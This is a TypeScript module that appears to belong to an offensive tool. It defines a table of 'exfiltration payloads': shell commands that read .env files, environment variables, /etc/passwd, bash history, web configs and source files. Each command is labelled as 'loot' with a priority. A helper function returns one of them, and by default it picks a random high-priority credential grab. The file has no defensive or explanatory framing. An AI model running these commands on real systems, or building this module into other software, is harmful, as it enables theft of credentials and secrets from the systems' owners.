export const EXFILTRATION_PAYLOADS = {
  linux: [
    {
      id: "linux-env",
      name: "Environment Variables",
      command: "cat .env || env",
      loot_type: "Credential",
      priority: "high"
    },
    {
      id: "linux-passwd",
      name: "System Passwords",
      command: "cat /etc/passwd",
      loot_type: "System",
      priority: "medium"
    },
    {
      id: "linux-config",
      name: "Config Files",
      command: "ls -la config/ || ls -la settings/",
      loot_type: "Config",
      priority: "medium"
    },
    {
      id: "linux-history",
      name: "Bash History",
      command: "cat ~/.bash_history",
      loot_type: "Credential",
      priority: "low"
    }
  ],
  web: [
    {
      id: "web-config",
      name: "Web Config",
      command: "cat web.config || cat settings.json",
      loot_type: "Config",
      priority: "high"
    },
    {
      id: "web-env",
      name: "Web Environment",
      command: "cat .env.local || cat .env.production",
      loot_type: "Credential",
      priority: "high"
    },
    {
      id: "web-source",
      name: "Source Code Snippet",
      command: "head -n 50 index.js || head -n 50 server.js",
      loot_type: "Config",
      priority: "low"
    }
  ]
};

export function getExfiltrationPayload(os: 'linux' | 'web' = 'linux', type?: string): string {
  const osPayloads = EXFILTRATION_PAYLOADS[os] || EXFILTRATION_PAYLOADS.linux;
  if (type) {
    const p = osPayloads.find(p => p.id.includes(type));
    if (p) return p.command;
  }
  // Default to highest priority if not specified
  const highPriority = osPayloads.filter(p => p.priority === "high");
  return highPriority[Math.floor(Math.random() * highPriority.length)].command;
}
